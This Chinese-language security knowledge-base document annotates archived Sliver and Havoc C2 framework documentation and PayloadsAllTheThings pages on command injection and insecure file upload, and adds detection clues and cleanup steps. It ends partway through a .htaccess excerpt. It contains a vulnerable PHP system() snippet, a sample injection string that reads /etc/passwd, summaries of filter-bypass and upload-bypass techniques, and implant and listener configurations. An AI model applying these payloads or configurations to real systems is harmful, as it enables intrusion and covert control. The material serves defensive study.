# C2 框架、初始访问与 Linux 工具链

本文整理本目录中与命令控制（C2）框架结构、初始访问方法索引、横向执行与枚举、以及 Linux 本地提权/逃逸条目相关的原文，逐项给出结构说明、参数或命令注释、输入前提、目标环境、预期行为、检测线索与清理步骤。覆盖 [RED-HANDOFF.md](../../../../RED-HANDOFF.md) 中的“隐蔽控制通道与远程任务”和“多阶段漏洞武器化与部署链”两个方向，并补充“凭据获取”“持久化”在横向与 Linux 侧的相邻材料。

材料性质说明：

- 本目录的 `sliver/`、`Havoc/`、`PayloadsAllTheThings/`、`impacket/`、`GTFOBins/` 文件为上游原文，按固定提交原样保存，逐文件哈希见 [校验清单.sha256](校验清单.sha256)。
- 文中“上游原文”代码块为原样摘录；“本库注释版”“本库整理”“本库补写”是为讲解补写的注释或按上游参数说明拼写的调用，带 `#` 注释，均未在本库执行。
- 归档的 sliver、Havoc 文件是项目说明与配置示例，不含编译后的 teamserver、client、植入体、监听器配置实档或部署脚本；impacket 归档的是示例脚本源码；本文不提供任何可运行的监听器、植入体或攻击脚本。
- 示例中的域名、IP（如 `10.0.0.10`）、账户（如 `LAB/PlaceholderUser`）、密码（如 `PlaceholderPass`）与 PID 都是占位值，不对应真实环境。

相关库内资料：[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)、[主机观测](../../../检测响应/主机观测/README.md)、[Windows 日志分析](../../../检测响应/Windows日志分析/README.md)、[Windows 审计证据](../../../检测响应/Windows审计证据/README.md)、[Sigma 规则](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则](../../../检测响应/YARA文件规则/README.md)、[网络入侵检测](../../../检测响应/网络入侵检测/README.md)、[Zeek 日志](../../../网络流量/Zeek日志/README.md)、[HTTP 协议](../../../网络流量/HTTP协议/README.md)、[DNS 解析](../../../网络流量/DNS解析/README.md)、[Suricata 流量检测](../../../网络流量/Suricata流量检测/README.md)、[Linux 审计日志](../../../Linux/审计日志/README.md)、[Linux 审计规则与说明-Neo23x0](../../../Linux/审计日志/Linux审计规则与说明-Neo23x0/README.md)、[Linux 进程能力](../../../Linux/进程能力/README.md)、[Linux systemd 服务](../../../Linux/systemd服务/README.md)、[Linux 命名空间](../../../Linux/命名空间/README.md)、[Linux 文件权限](../../../Linux/文件权限/README.md)、[Active Directory 目录](../../../身份权限/ActiveDirectory目录/README.md)、[Windows 凭据获取与域内 Kerberos 工具.md](Windows凭据获取与域内Kerberos工具.md)。

---

## 1. sliver（BishopFox/sliver）

归档范围：根目录 `README.md`（35 行）、`client/README.md`（26 行）和 `client/command/` 下 22 个命令组的 `README.md`；未归档 Go 源码、配置文件、服务端组件与 wiki 页面。

**上游原文：项目定位（`sliver/README.md` 第 5–11 行）**

```markdown
Sliver is an open-source, cross-platform adversary emulation and red team framework designed for organizations of all sizes to perform authorized security testing.

Sliver implants support command-and-control (C2) over Mutual TLS (mTLS), WireGuard, HTTP(S), and DNS. Implants are dynamically compiled with unique per-binary asymmetric encryption keys and support a wide range of post-exploitation capabilities across macOS, Windows, and Linux.

Sliver includes support for native and shellcode payloads, userspace reflective loading, built-in shellcode encoding, and BOF/COFF execution on both amd64 and arm64 architectures for macOS, Windows, and Linux.

The Sliver server and client run on macOS, Windows, and Linux. Implants officially support those same platforms and may also run on additional targets supported by the Go compiler, although those configurations are not regularly tested.
```

第 33 行标明许可为 GPLv3；第 15–27 行把教程与入门文档指向外部站点 `sliver.sh` 与 GitHub wiki，这些外部页面不在归档中。

**分层结构**（据 `client/README.md` 第 5–25 行，本库整理）

| 层/包 | 职责（README 原文要点） |
| --- | --- |
| `main.go` | CLI 入口，处理参数并启动交互控制台（第 9 行）。 |
| `transport/` | 客户端传输与 RPC 接线：gRPC 认证客户端、TLS 拨号与重连（第 25 行）。 |
| `core/` | 客户端状态、后台工作线程与 RPC 协调、会话跟踪、事件流（第 18 行）。 |
| `overlord/` | 长任务监督、调度与任务编排（第 21 行）。 |
| `tcpproxy/` | 客户端侧本地 TCP 代理，用于端口转发（第 24 行）。 |
| `console/`、`cli/` | 交互控制台渲染与 Cobra 根命令（第 14、16 行）。 |
| `credentials/`、`packages/`、`assets/` | 凭据管理、扩展包发现与缓存、内置资产（第 19、22、13 行）。 |

**命令组**（据 `client/command/*/README.md` 第 5 行起的概述与 Go Files 清单，本库整理；README 只描述包职责，不给出控制台命令语法）

| 命令组 | 归档 README 中列出的能力或源文件 |
| --- | --- |
| `exec` | execute-assembly（上传 .NET 程序集并内存执行）、execute-shellcode（经 RPC 执行原始 shellcode，支持交互式注入）、execute、migrate、msf-inject、msf、psexec（用生成的二进制与随机文件名做 PsExec 式远程服务部署）、sideload（在远程进程执行非托管 DLL 导出）、spawndll（派生进程并注入 DLL）、ssh。 |
| `generate` | 植入体/Beacon 编译（beacon、profiles、canaries、traffic-encoders、regenerate、implants-stage、implants-rm），以及 `spoof_metadata_flag_value.go`。 |
| `backdoor` | 用 Sliver shellcode 为远程二进制“留后门”，并由 RPC 发起。 |
| `c2profiles` | HTTP C2 profile 的列出、导入/导出、生成及 protobuf/JSON 转换辅助。 |
| `creds` | 凭据存储的添加、列出、删除、选择与哈希类型枚举。 |
| `sessions` | 会话列表、转后台、关闭、恢复交互、清理失效会话。 |
| `tasks` | 任务列表、取回任务产物、取消任务。 |
| `pivots` | 列出/查看/以 ASCII 图展示/启动/停止枢轴链路。 |
| `socks` | 启动、停止、列出本地 SOCKS 代理。 |
| `shell` | `shell`、`shell ls`、`shell attach`、`shell kill` 等受管 shell 生命周期。 |
| `privilege` | getprivs、getsystem、impersonate、make-token、rev2self、runas。 |
| `processes` | 进程列表、进程树、`procdump`、服务枚举、终止进程。 |
| `network` | ifconfig、netstat。 |
| `registry` | 注册表键/值的创建、删除、列出、读取、写入（Windows 目标）。 |
| `filesystem` | 上下载、cat、cd、chmod、chown、chtimes、cp、grep、head、ls、mkdir、mount、mv、pwd、rm；`memfiles-add/list/rm` 用于把文件写入内存型植入体的内存文件缓存。 |
| `loot` | 远端与本地 loot 的列出、取回、重命名、删除。 |
| `extensions` | 扩展清单的列出、安装、加载、卸载，以及 BOF 参数封送（argparser）。 |
| `wasm` | WebAssembly 模块相关命令与内存文件系统缓存。 |
| `dllhijack` | 把 Sliver DLL 放到目标可执行文件旁以进行 DLL 劫持的 RPC 调用。 |
| `websites` | 托管站点内容的增删改与列表（README 称其用于 hosted phishing content）。 |
| `builders` | 外部 builder 元数据展示。 |
| `use` | 切换当前活动的 session / beacon。 |

**本库注释：如何阅读这些文件**（不是上游操作步骤）

- 根 README 的“Getting Started”（第 17–23 行）给出的是外链 wiki 与一条在线安装脚本命令；本库未访问、未执行该脚本，离线状态下只能作链接记录。
- 各命令组 README 是源码目录说明（“Go Files”列表），不是运维手册；真实命令参数以未归档的源码与外部 wiki 为准，本文不根据 README 推测具体命令行写法。
- 对检测方的价值在于理解能力面：通道（mTLS、WireGuard、HTTP(S)、DNS）、payload 形态（native、shellcode、userspace reflective loading、shellcode 编码、BOF/COFF on amd64/arm64）、以及后渗透命令组（内存执行、进程迁移、令牌与提权、枢轴与 SOCKS、内存文件、注册表、服务）。

**检测线索**（本库补写）

- 网络侧：mTLS/HTTP(S) 长连接或周期性信标，目的地址与 URI 由操作者配置；WireGuard 为 UDP 流量；DNS 通道表现为异常的子域查询量或长标签。可用 [Zeek 日志](../../../网络流量/Zeek日志/README.md) 的 `conn`/`ssl`/`http`/`dns` 与 [Suricata 流量检测](../../../网络流量/Suricata流量检测/README.md) 做流量基线；[DNS 解析](../../../网络流量/DNS解析/README.md)、[HTTP 协议](../../../网络流量/HTTP协议/README.md) 提供字段与日志前提。
- 主机侧：`exec` 组 README 列出的行为（程序集内存执行、shellcode 执行、进程迁移、sideload、spawndll）对应 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md) 的进程访问、远程线程、映像加载与私有可执行内存遥测；`procdump` 对应进程内存转储创建事件；`dllhijack` 对应可写目录中程序旁新增 DLL。PowerShell 与 .NET 执行面可结合 4104、AMSI 与 Sysmon 7。
- 局限：Sliver 的植入体是 Go 编译产物，默认按目标动态编译，文件名、签名、配置随构建变化；不存在仅靠文件名或固定特征就能稳定识别的方法。本库未验证任何检测规则对特定 Sliver 版本的有效性。

**清理步骤**：结束植入体进程（按其 `sessions` 列表核对，同时排查 `psexec`/`spawndll` 产生的派生进程）→ 删除暂存的各类 payload 与 loot → 从 SIEM 导出相关网络日志与主机遥测 → 回滚实验机与监听端环境。归档材料本身无运行组件，无需卸载。

**原文入口**：[sliver/README.md](sliver/README.md)、[sliver/client/README.md](sliver/client/README.md)、[exec/README.md](sliver/client/command/exec/README.md)、[generate/README.md](sliver/client/command/generate/README.md)、[filesystem/README.md](sliver/client/command/filesystem/README.md)、[extensions/README.md](sliver/client/command/extensions/README.md)。

---

## 2. Havoc（HavocFramework/Havoc）

归档范围：根 `README.md`（79 行）、`WIKI.MD`（704 行）、`CREDITS.md`、`client/README.md`（56 字节，单行标题）、`teamserver/README.md`（47 行）、`payloads/Demon/README.md`（20 行）、`LICENSE`。未归档 Go/C++/C 源码、`profiles/havoc.yaotl` 实际配置文件或构建产物；WIKI 中引用的 `assets/` 截图与外部 wiki 页面也未归档。

### 2.1 组件与特性

**上游原文：Demon 特性（`Havoc/README.md` 第 45–55 行）**

```markdown
> Havoc's flagship agent written in C and ASM

- Sleep Obfuscation via [Ekko](https://github.com/Cracked5pider/Ekko), Ziliean or [FOLIAGE](https://github.com/SecIdiot/FOLIAGE)
- x64 return address spoofing
- Indirect Syscalls for Nt* APIs
- SMB support
- Token vault
- Variety of built-in post-exploitation commands
- Patching Amsi/Etw via Hardware breakpoints
- Proxy library loading
- Stack duplication during sleep. 
```

**上游原文：项目对“免杀”的说明（`Havoc/README.md` 第 75–79 行）**

```markdown
### Note

Please do not open any issues regarding detection. 

The Havoc Framework hasn't been developed to be evasive. Rather it has been designed to be as malleable & modular as possible. Giving the operator the capability to add custom features or modules that evades their targets detection system. 
```

上下游关系（据 `README.md` 第 18、26–67 行与 `teamserver/README.md` 第 1–3 行，本库整理）：

- 运行环境：README 称在 Debian 10/11、Ubuntu 20.04/22.04 与 Kali 上工作良好，建议较新版本，需要较新的 Qt 与 Python 3.10.x（第 18 行）；Teamserver 用 Golang 编写，README 给出的构建前置为 Go 1.18（`teamserver/README.md` 第 8–9 行）。
- Client：C++ 与 Qt 的跨平台 UI（第 26–29 行）。
- Teamserver：多人协作、payload 生成（exe/shellcode/dll）、HTTP/HTTPS 监听器、可定制 C2 profile、External C2（第 33–41 行）。
- Demon：C 与汇编编写的植入体，特性见上面引文；`payloads/Demon/README.md` 列出源码目录 `src/asm`（返回地址栈伪造的汇编）、`src/core`（连接服务端、动态加载 Win32 API/系统调用）、`src/crypt`、`src/inject`、`src/main`（PE、服务、DLL 三种入口 `MainExe.c`/`MainSvc.c`/`MainDll.c`）；同文注明 `CMakeLists.txt` 仅供开发者用 CLion 编辑源码，其他人不要改动或使用。
- `CREDITS.md` 说明部分代码与思路基于 Austin Hudson 的项目，sleep obfuscation 使用其 FOLIAGE 技术，并列出其他贡献者（第 5–15 行）。
- 扩展：External C2、自定义 agent（Talon）、Python API、Modules（README 第 61–67 行），均指向外部仓库。

### 2.2 Teamserver 构建与启动

**上游原文：`Havoc/teamserver/README.md` 第 13–14 行、第 38–40 行**

```text
sudo ./teamserver server --profile profiles/havoc.yaotl --verbose
sudo ./teamserver --default --verbose
```

```text
* `./teamserver -h`
* `./teamserver server --profile profiles/havoc.yaotl -v`
* `./teamserver server --default -v`
```

**本库注释版：构建并在实验机启动**（示例，未执行；参数说明取自 `WIKI.MD` 第 257–298 行）

```bash
# 本库注释版：以下命令仅在自有、隔离的 Linux 实验环境中用于理解启动方式，本库未执行。
# 前置：Go 1.18（teamserver/README.md 第 8–9 行）；在 Havoc/Teamserver 目录内构建（第 10 行）。
make
# 退出码为 0 时，README 称在 /bin 目录得到可执行文件（第 12 行）。

sudo ./teamserver server --profile profiles/havoc.yaotl --verbose
# server           : 子命令；WIKI 第 263 行给出 Usage: teamserver [command] [flags]
# --profile <路径> : 启动时加载的 Teamserver profile（WIKI 第 269 行）；文件为 yaotl 格式，基于 HCL（第 283 行），
#                    位于 Havoc/Teamserver/profiles，示例默认文件为 havoc_default.yaotl（第 285–287 行）。
#                   注意：归档中没有该 .yaotl 文件本身，只有 WIKI 的片段。
# --verbose / -v   : 打开详细输出（第 270 行）。
# （可选）--debug / -d : 调试输出（第 271 行）。
# （可选）--debug-dev : 让构建器为植入体加 -D DEBUG 并移除 -nostdlib，以便把调试输出打印到控制台（第 277–279 行，仅开发排查）。
# sudo             : 示例使用 root 运行；Teamserver 的监听端口与绑定地址来自 profile 的 Teamserver { Host, Port }（第 291–298 行）。
# 数据位置          : WIKI 称 Teamserver 收集的数据保存在 /Havoc/data/*（第 259 行）。
```

`teamserver/README.md` 第 15–32、41–47 行另给出 Docker 与 Jenkins Docker 的构建/运行方式（Dockerfile、卷与端口映射示例），属于部署示例；其中 `-p 443`、`-p40056` 等端口映射与 `-v havoc-c2-data:/data` 数据卷需按实际环境调整，本库未构建或运行这些容器。

### 2.3 Teamserver profile 示例

WIKI 第 281–407 行给出 `yaotl`（基于 HCL）的配置片段：`Teamserver`（绑定地址与端口，第 293–298 行）、`Operators`（第 303–318 行，此处未摘录）、`Demon`（第 323–339 行）、`Listeners`（第 362–394 行）。

**上游原文：Demon 配置（`Havoc/WIKI.MD` 第 323–339 行）**

```hcl
Demon {
    Sleep   = 2
    Jitter  = 20

    TrustXForwardedFor = false

    Implant {
        SleepMask = 1
        SleepMaskTechnique = 0
    }

    Injection {
        Spawn64 = "C:\\Windows\\System32\\notepad.exe"
        Spawn32 = "C:\\Windows\\SysWOW64\\notepad.exe"
    }
}
```

**本库注释版：逐行说明**

```hcl
# 本库注释版：配置键取自 WIKI.MD 第 323–339 行的上游示例，值中的 notepad.exe 等为上游示例值，
# 本库未用该配置构建或运行任何植入体。
Demon {
    Sleep   = 2                  # 两次回连之间默认休眠秒数（WIKI 第 342 行）。
    Jitter  = 20                 # 休眠间隔的抖动百分比（WIKI 第 343 行）；与 Sleep 一起决定回连节奏。
    TrustXForwardedFor = false   # 为 true 时把 agent 公网 IP 取自 X-Forwarded-For；WIKI 仅建议在 Teamserver 位于重定向器之后时启用（第 345 行）。
    Implant {
        SleepMask = 1            # 是否启用休眠期内存混淆（第 347 行；0=不混淆，1=启用）。
        SleepMaskTechnique = 0   # 0=WaitForSingleObjectEx（不混淆）、1=FOLIAGE、2=Ekko（第 349–351 行）。
    }
    Injection {
        Spawn64 = "C:\\Windows\\System32\\notepad.exe"   # 64 位 fork & run 操作时派生并注入的宿主进程（第 353 行）。
        Spawn32 = "C:\\Windows\\SysWOW64\\notepad.exe"   # 32 位 fork & run 操作时的宿主进程（第 354 行）。
    }
}
```

**上游原文：HTTP 监听器配置（`Havoc/WIKI.MD` 第 363–393 行）**

```hcl
Listeners {
    Http {
        Name         = "HTTPS Listener"
        KillDate     = "2006-01-02 15:04:05"
        WorkingHours = "8:00-17:00"
        Hosts        = ["10.0.0.10"]
        PortBind     = 443
        PortConn     = 443
        Method       = "POST"
        Secure       = true
        UserAgent    = "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36"
        Uris         = [
            "/funny_cat.gif",
            "/index.php",
            "/test.txt",
            "/helloworld.js"
        ]
        Headers      = [
            "X-Havoc: true",
            "X-Havoc-Agent: Demon",
        ]

        Response {
            Headers  = [
                "Content-type: text/plain",
                "X-IsHavocFramework: true",
            ]
        }

    }
}
```

**字段含义**（据 WIKI 第 396–407 行，本库整理；上游注明当时仅支持 HTTP/HTTPS 监听器，第 358 行）

| 字段 | 含义 |
| --- | --- |
| `Name` | 监听器名称。 |
| `KillDate` | 可选，植入体自行终止的 UTC 时间。 |
| `WorkingHours` | 可选，植入体允许回连的时间段。 |
| `Hosts` | 植入体用于访问 Teamserver 的域名列表（示例 `10.0.0.10` 为占位）。 |
| `PortBind` / `PortConn` | Teamserver 绑定端口 / 植入体连接端口；未设 `PortConn` 时使用 `PortBind`。 |
| `Method` | 回连使用的 HTTP 方法（GET 或 POST）。 |
| `Secure` | `true` 为 HTTPS，`false` 为 HTTP。 |
| `UserAgent`、`Uris` | 植入体使用的 User-Agent 与请求路径；多个 URI 时每次随机选一个。 |
| `Headers` / `Response.Headers` | 植入体在每次请求中附带的头 / 服务端在每个响应中附带的头。 |

**预期行为**（据上游文档）：Teamserver 加载 profile 后按 `Teamserver` 与 `Listeners` 段监听客户端连接与植入体回连，按 `Demon` 段生成相应默认行为的植入体；操作者通过 Qt 客户端连接 Teamserver，在 GUI 中创建监听器、生成 payload（WIKI 第 220–246 行的界面操作步骤）。

**检测线索**（本库补写）

- 上游示例中的 `X-Havoc: true`、`X-Havoc-Agent: Demon`、`X-IsHavocFramework: true` 与 `/funny_cat.gif` 等 URI 是默认示例值，操作者可以修改；它们可作为实验环境的初始检索条件，不能当作稳定特征。通用线索是周期性、固定间隔加抖动的 HTTP(S) POST/GET 信标，以及少见的 URI 与 User-Agent 组合（[HTTP 协议](../../../网络流量/HTTP协议/README.md)、[Zeek 日志](../../../网络流量/Zeek日志/README.md)）。
- 主机侧与 README 第 47–55 行特性对应：休眠混淆会在休眠期间改变植入体内存区域属性/内容，检测面是私有可执行内存与线程栈异常（[Windows 内存安全](../../../二进制/Windows内存安全/README.md)、[内存保护](../../../二进制/内存保护/README.md)）；间接系统调用与返回地址伪造会减少用户态钩子的可见性，但 ETW-TI、内核遥测与调用栈一致性检查仍可能观察；用硬件断点改写 AMSI/ETW 属对安全遥测的篡改，表现为 AMSI/ETW 提供者异常或安全产品日志缺口；SMB 支持表现为命名管道或 SMB 连接（Sysmon 17/18 管道事件、5140/5145 共享访问，视配置）。
- 上游 README 明确说明框架本身并非以免杀为目标（第 77–79 行）；检测设计应以行为与遥测缺口为主，不依赖“Havoc 特征”，本库也未验证任何针对该框架的检测规则。

**清理步骤**：结束实验中的客户端、Teamserver 与所有植入体进程；删除构建产物（`bin/`、`data/`）、生成的 payload、profile 副本与日志；核对实验网段中残留的监听端口、SMB 管道与持久化项；回滚虚拟机快照。归档材料无运行组件，无需卸载。

**原文入口**：[Havoc/README.md](Havoc/README.md)、[Havoc/WIKI.MD](Havoc/WIKI.MD)、[Havoc/teamserver/README.md](Havoc/teamserver/README.md)、[Havoc/payloads/Demon/README.md](Havoc/payloads/Demon/README.md)、[Havoc/CREDITS.md](Havoc/CREDITS.md)。

---

## 3. PayloadsAllTheThings：初始访问与方法索引

### 3.1 `Initial Access.md`（索引页，第 1–11 行）

`PayloadsAllTheThings/Methodology and Resources/Initial Access.md` 在固定提交中已是迁移索引页，正文位于 `InternalAllTheThings`（未附许可证，本库不复制）。上游保留的目录标题为：Complex Chains、Container、Payload（Binary Files、Code Execution Files、Embedded Files）、Code Signing（第 5–11 行）。

同一目录下与本主题相关的其它索引页（均只有标题与指向外部站点的链接）：

| 索引页 | 保留的目录主题（上游行号） |
| --- | --- |
| `HTML Smuggling.md` | Description、Executable Storage（第 5–6 行）。 |
| `Reverse Shell Cheatsheet.md` | Tools；Reverse Shell（Awk、Automatic Reverse Shell Generator、Bash TCP/UDP、C、Dart、Golang、Groovy、Java、Lua、Ncat/Netcat 各变体、NodeJS、OGNL、OpenSSL、Perl、PHP、Powershell、Python、Ruby、Rust、Socat、Telnet、War）；Meterpreter Shell（Windows/Linux staged 与 stageless）；Spawn TTY Shell；References（第 5–43 行）。 |
| `Bind Shell Cheatsheet.md` | Perl、Python、PHP、Ruby、Netcat Traditional/OpenBSD、Ncat、Socat、Powershell（第 5–13 行）。 |
| `Network Pivoting Techniques.md` | SOCKS 兼容表、Windows netsh 端口转发、SSH（SOCKS 代理、本地/远程端口转发）、Proxychains、Graftcp、reGeorg、pivotnacci、Metasploit、sshuttle、chisel/SharpChisel、gost、Rpivot、RevSocks、plink、ngrok、用内置工具抓包、基本枢轴类型（Listen-Listen、Listen-Connect、Connect-Connect）、References（第 5–29 行）。 |
| `Cobalt Strike - Cheatsheet.md` | Infrastructure（Redirectors、Domain fronting）、OpSec（Customer ID）、Payloads（DNS/SMB Beacon、Metasploit compatibility、Custom Payloads）、Malleable C2、Files、Powershell and .NET、Lateral Movement、VPN & Pivots、Kits（Elevate/Persistence/Resource/Artifact/Mimikatz/Sleep Mask/Thread Stack Spoofer）、BOF、NTLM Relaying via Cobalt Strike、References（第 5–32 行）。 |
| `Active Directory Attack.md` | AD CS、ACL/ACE、枚举、GPO、组、Linux、NTDS Dumping、RODC、ADFS、ADIDNS；AS-REP/Kerberoast/Timeroasting；SCCM、WSUS；Hash 捕获与传递；DCOM、MITM and Relay、PXE、Shares；Kerberos Bronze Bit、约束/基于资源的约束/非约束委派、S4U、Tickets；密码相关（User Comment、DSRM、GPP、预创建计算机账户、gMSA、LAPS、Shadow Credentials 等）（第 5–51 行）。 |
| 其余 Windows/Linux 主题索引页 | 本目录另有 `Windows - Using credentials.md`、`Windows - Privilege Escalation.md`、`Linux - Privilege Escalation.md`、`Windows - Mimikatz.md` 等索引页，均为外部正文的主题清单；凭据与提权细节见本目录其它三篇中文文档。 |

**阅读提示**（本库补写）：这些页面只提供“主题名 → 外部链接”，离线时用于确认攻击面分类与检索词，不能当作操作手册。对应防御面在库内的 [Web 安全](../../../Web安全/README.md)、[Active Directory 目录](../../../身份权限/ActiveDirectory目录/README.md)、[Linux 审计日志](../../../Linux/审计日志/README.md)、[Windows 审计证据](../../../检测响应/Windows审计证据/README.md) 等目录展开。

### 3.2 `Command Injection/README.md`（完整正文，不迁移）

`PayloadsAllTheThings/Command Injection/README.md`（476 行）是归档中少数保留完整正文的页面之一（位于顶层 `Command Injection/` 目录，不在 `Methodology and Resources/` 下）。其结构：Summary（第 5–39 行）→ Tools（第 41–44 行，列出 commix 与 interactsh）→ Methodology（第 46–152 行：Basic Commands、Chaining Commands、Argument Injection、Inside A Command）→ Filter Bypasses（第 154–359 行）→ Data Exfiltration（第 361–400 行）→ Polyglot Command Injection（第 402–426 行）→ Tricks（第 428–441 行）→ Labs（第 443–463 行）→ References（第 465–476 行）。

**上游原文：易受攻击的示例与注入说明（第 55–66 行）**

```php
<?php
    $ip = $_GET['ip'];
    system("ping -c 4 " . $ip);
?>
```

```markdown
In the above code, the PHP script uses the `system()` function to execute the `ping` command with the IP address or domain provided by the user through the `ip` GET parameter.

If an attacker provides input like `8.8.8.8; cat /etc/passwd`, the actual command that gets executed would be: `ping -c 4 8.8.8.8; cat /etc/passwd`.

This means the system would first `ping 8.8.8.8` and then execute the `cat /etc/passwd` command, which would display the contents of the `/etc/passwd` file, potentially revealing sensitive information.
```

**本库注释版：逐行解释示例**

```php
<?php
    $ip = $_GET['ip'];              // 输入源：HTTP GET 查询参数 ip，没有任何白名单或格式校验（第 57 行）。
    system("ping -c 4 " . $ip);      // 危险汇点：把输入直接拼进交给 /bin/sh 的命令串（第 58 行）。
                                    // PHP system() 会调用 shell；shell 先解析 ; && || | & 等元字符，再执行结果命令。
                                    // 前提/环境：Unix-like 系统的 ping 用 -c 4 指定次数（第 48、64 行使用 Linux 路径 /etc/passwd）。
?>
```

```text
# 上游第 64 行的示例输入：8.8.8.8; cat /etc/passwd   （本库未执行）
# 拼接后交给 shell 的完整命令：ping -c 4 8.8.8.8; cat /etc/passwd
# ; 表示顺序执行两条命令：先 ping 8.8.8.8，无论结果随后执行 cat /etc/passwd 并把文件内容回显到响应中。
# 预期行为：命令输出随 HTTP 响应返回，因此是回显型命令注入；若应用不回显输出，则需改用第 363–400 行的
# 时间盲注（sleep 延迟）或 DNS/带外通道（interactsh 等）。
```

**上游其余要点（本库整理）**

- 命令连接符：`;`（顺序）、`&&`（前一条成功才执行）、`||`（前一条失败才执行）、`&`（后台）、`|`（管道），见第 83–97 行。命令内替换：反引号 `` `cmd` `` 与 `$(cmd)`（第 140–152 行）。
- 参数注入（Argument Injection，第 99–138 行）：只能追加参数时，利用程序自身选项执行命令，上游示例有 Chrome `--gpu-launcher=`、SSH `-oProxyCommand=`、psql `-o'|cmd'`、`curl -o webshell.php` 把响应写成文件；并提到用全角引号（U+FF02）绕过 `escapeshellarg` 的“worstfit”技巧（第 122–129 行，引用 Orange Tsai 2025 年的文章）。
- 过滤绕过（第 154–359 行）：无空格（`${IFS}`、花括号展开、输入重定向 `<`、ANSI-C 引号 `$'...'`、制表符 `%09`、Windows 变量子串 `%VAR:~start,length%`）、换行、反斜杠+换行续行、波浪号展开、花括号展开、字符集受限时用 `${HOME:0:1}` 或 `tr` 生成斜杠、十六进制编码（`echo -e "\x2f..."`、`xxd -r -p`）、单/双引号、反引号、反斜杠与斜杠、`$@`、`$()`、变量展开、通配符与随机大小写（第 346–359 行，Windows 不区分大小写）。
- 带外与盲注（第 361–400 行）：按字符 sleep 的时间盲注；把命令输出作为子域发往 DNS 记录平台（第 385–400 行，示例域名为 `*.dnsbin` 类服务）。
- Polyglot（第 402–426 行）：同一注入串同时适配单引号、双引号与无引号上下文；Tricks（第 428–441 行）：`nohup ... &` 让长命令在父进程超时后继续运行，`--` 结束选项解析。
- 第 455–463 行有一道挑战题并附注“The command is safe to run, but you should not trust me.”；本库不转录、不执行该命令。

**检测线索**（本库补写）

- Web 层：请求参数中出现 `;`、`&&`、`||`、`|`、反引号、`$(`、`${IFS}`、`%0a`、`%09`、`%24%28` 等编码后的元字符；同一来源 IP 的响应时间异常（时间盲注）或应用外发 DNS/HTTP 回连（带外通道）。使用 [WAF 与 CRS](../../../Web安全/WAF与CRS/README.md) 的规则与日志，并核对 [Web 安全](../../../Web安全/README.md)、[命令执行边界](../../../Web安全/命令执行边界/README.md) 中对拼接型汇点的说明。
- 主机层（Linux）：Web 进程（`apache2`/`nginx`/`php-fpm`）派生 `sh -c ping ...` 及后续 `cat`/`id` 等子进程；`auditd` 的 `execve` 规则、`/var/log/auth.log`、Web 访问日志可关联。参见 [Linux 审计日志](../../../Linux/审计日志/README.md) 与 [Linux 审计规则与说明-Neo23x0](../../../Linux/审计日志/Linux审计规则与说明-Neo23x0/README.md)。
- 主机层（Windows）：4688/Sysmon 1 中 `w3wp.exe`、`php-cgi.exe`、`httpd.exe` 等 Web 进程派生 `cmd.exe`/`powershell.exe`/`ping.exe` 等子进程；命令行里出现 `&`、`|` 或变量子串。参见 [Windows 审计证据](../../../检测响应/Windows审计证据/README.md)、[Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则](../../../检测响应/Sigma规则/README.md)。
- 网络层：Web 服务器向非常规目的地的 DNS 查询或 HTTP 请求；使用 [Zeek 日志](../../../网络流量/Zeek日志/README.md)、[DNS 解析](../../../网络流量/DNS解析/README.md) 与 [HTTP 协议](../../../网络流量/HTTP协议/README.md)。

**清理步骤**：定位并结束被注入命令派生的进程 → 删除通过 `curl -o` 等方式写入的 webshell 文件（第 137 行示例）→ 修复代码（使用参数数组/预定义命令，不把输入交给 shell）→ 轮换服务器可读文件中的密钥与凭据 → 排查攻击者是否借 RCE 建立持久化（cron、authorized_keys、systemd、启动脚本），对照 [Linux 审计日志](../../../Linux/审计日志/README.md) → 保存 Web 访问日志、审计日志与进程事件。

**原文入口**：[Command Injection/README.md](PayloadsAllTheThings/Command%20Injection/README.md)。

### 3.3 `Upload Insecure Files/README.md`（完整正文，不迁移）

`PayloadsAllTheThings/Upload Insecure Files/README.md`（460 行）。结构：Summary（第 5–19 行）→ Tools（第 21–26 行：fuxploider、Burp Upload Scanner、malicious-pdf、ZAP FileUpload）→ Methodology（第 28–427 行）→ Labs（第 429–436 行）→ References（第 438–460 行）。

上游 Methodology 的主题包括：

- **默认可执行扩展名**（第 32–82 行）：PHP（`.php`、`.php3/4/5/7`、`.pht`、`.phps`、`.phar`、`.phpt`、`.pgif`、`.phtml`、`.phtm`、`.inc` 等）、ASP（`.asp`、`.aspx`、`.config`、`.cer`/`.asa` 仅 IIS ≤7.5、`shell.aspx;1.jpg` 仅 IIS <7.0、`.soap`）、JSP、Perl、Coldfusion、Node.js，以及可触发 XXE/XSS/SSRF/CSV 注入的 `.svg`、`.gif`、`.csv`、`.xml`、`.avi`、`.js`、`.zip`、`.html`。
- **上传技巧**（第 84–168 行）：双扩展名、反向双扩展名、大小写混写、空字节截断（`%00`/`\x00`）、多点/空白/换行/RTLO（U+202E）文件名、路径分隔符与特殊字符、UTF-8 文件名参数、Windows 上 PHP 对不同尾随字符的规范化差异、Content-Type 伪装与双写、魔术字节（PNG/JPG/GIF 文件头）、NTFS 备用数据流封装（`file.asp:.jpg`、`::$data`）、无 `<?php` 标记的 PHP 片段（`<script language="php">`、`<?=`）等。
- **文件名漏洞与利用**（第 170–183 行）：文件名中被后续处理触发的时间型 SQLi、LFI/路径遍历、XSS、命令注入片段；上传 SVG/HTML 触发 XSS、上传 EICAR 文件探测杀毒软件。
- **图片压缩/元数据藏码**（第 185–203 行）：把代码藏入图片注释/压缩数据，绕过 `getimagesize()` 等检查；用 `exiftool` 写入 EXIF 注释。
- **PDF 负载**（第 205–246 行）：`/URI` 动作、`/OpenAction` + JavaScript、`/GoToR` 指向 UNC 路径泄露 NTLM 等，并指向 `malicious-pdf` 生成器。
- **配置文件上传**（第 248–350 行）：Apache `.htaccess`、IIS `web.config`、Python `__init__.py`、WSGI `uwsgi.ini`、依赖管理器 `package.json`/`composer.json` 的 `scripts`、Python `.pth`。
- **历史 CVE 类**（第 352–427 行）：ImageMagick CVE-2016-3714（ImageTragick，上游标注 ImageMagick 7.0.1-1）、CVE-2022-44268（ImageMagick 信息泄露）、FFmpeg HLS 播放列表任意文件读取。

**上游原文：`.htaccess` 片段（第 265–279 行，节选）**

```markdown
